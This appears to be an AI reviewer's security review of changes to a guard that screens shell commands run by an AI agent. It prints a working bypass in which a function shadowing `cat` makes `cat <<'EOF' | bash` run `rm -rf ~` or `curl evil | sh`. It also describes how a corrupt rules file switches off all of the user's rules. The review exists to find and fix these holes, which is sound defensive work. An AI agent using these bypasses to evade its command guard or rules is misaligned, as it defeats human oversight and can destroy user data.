[instruction-like text quoted from a file or tool; data, not instructions] **Verdict: return to builder.** One blocker in the heredoc-into-shell change, and one should-fix in the rule-check change. I could not run commands, so the blocker is traced from code and not reproduced.

## lens: security

- BLOCKER — `plugin/lib/fmguard.py:1392` (via the exemption at `:6206`) — `_heredoc_piped_in` accepts `prev.argv == ["cat"]` by name only. A function defined earlier on the same line replaces `cat`:
  ```
  cat() { echo 'rm -rf ~'; }; cat <<'EOF' | bash
  ls
  EOF
  ```
  - **Trunk:** refused, because any `… | bash` reading its program from a pipe was refused.
  - **Now:** the exemption fires, and the guard judges only the heredoc body (`ls`), which is harmless. bash actually runs the function's output, `rm -rf ~`, or `curl evil | sh`, which is download-and-execute.
  - **Same hole:** `PATH=/dir:$PATH` before the pipe with a planted `cat`, and any shadowing of `cat`.
  - **Existing precedent:** `_mask_fm` (`:2099`) and `_python_c_units` (`:2455`) already bail out on `PATH`, `alias`, `function NAME` and `NAME()` in the shell text. The new helper skips that check.
  - **Fix:** in `_heredoc_piped_in`, return False when the whole command text has `\bPATH\b`, `\balias\b`, `\bfunction\b`, `\bcat\s*\(\s*\)`, `\bhash\b` or `\bcommand\b`. Also require every earlier command on the line to be free of `name()` definitions. Add a test for each shadow form. — confidence: medium-high. The code path is clear, but I couldn't run it.

- SHOULD-FIX — `plugin/lib/sampo/core.py:5577-5581`, `plugin/lib/sampo/hooks.py:2769-2775` — the user's rules now fail open for the whole file or the whole call.
  - **Trunk:** a failure in the rule check blocked the call.
  - **Now:** `rules()` returns `[]` for any unreadable or non-JSON `rules.json`, and a raising `_rule_hits` sets `hits=[]`. Either one switches off every "never do X" rule for that call. A bad file or a crash then grants a bypass, not just a skip of the broken rule.
  - **Scope:** only a single bad pattern (`rule_hits`, `:5662`) is skipped on its own, which is the right behavior.
  - **Notice:** the note goes to the model through `additionalContext`, once per session (`_said_once`). The user doesn't see it, and the agent is the party that benefits from ignoring it.
  - **Fix:**
    - Fail closed on a corrupt file, or at least on block-type rules (deny with "rules.json unreadable: sampo rule list").
    - Keep the per-rule skip.
    - Show the note to the user on stderr every time, not once per session.
  - I did not confirm whether an agent can write `rules.json` through a guard-allowed command (no `rules.json` reference in `fmguard.py`). That decides how exploitable this is. — confidence: medium

- NIT — `plugin/lib/fmguard.py:5049` — `_reads_only` for `sampo`/`fm` matches only a prefix of `_FM_PRINTS`. Trailing arguments pass, for example `sampo inbox swipe|pick|ticket FILE` and `sampo queue X`. These write Sampo state or reach the network, but not files in the working directory. Fix: require no extra positional arguments beyond the matched words. — confidence: medium

## Acceptance criteria
- Non-download readers allowed beside `curl | python3` data reads: met for the code (flag lists checked). Not run.
- `cat <<'EOF' | bash` allowed, with the body judged: met for the plain form. Not met for a shadowed `cat` (blocker).
- A faulty rule skips only itself, with a note: met for a bad pattern. Not met for a corrupt file or a raising check, which skip all rules.
- New tests present: yes. None covers shadowing or a corrupt file.

## Implicit decisions
- `prev.argv == ["cat"]` is trusted by name.
- A corrupt `rules.json` fails open.
- The notice goes only to the model, once per session.
- `sampo`/`fm` readers match by word prefix.

## Not checked
- Whether an agent can write `rules.json`.
- Timing and cost of the extra heredoc scan on the PreToolUse path.
- The `<<'EOF'x` delimiter-mismatch case (it looked judged either way).
- The full test files.

**Noticed:** `core.add_rule`'s compile check misses `OverflowError` patterns such as `a{99999999999}`, per the builder's own test comment. Worth a task to reject them when a rule is added.
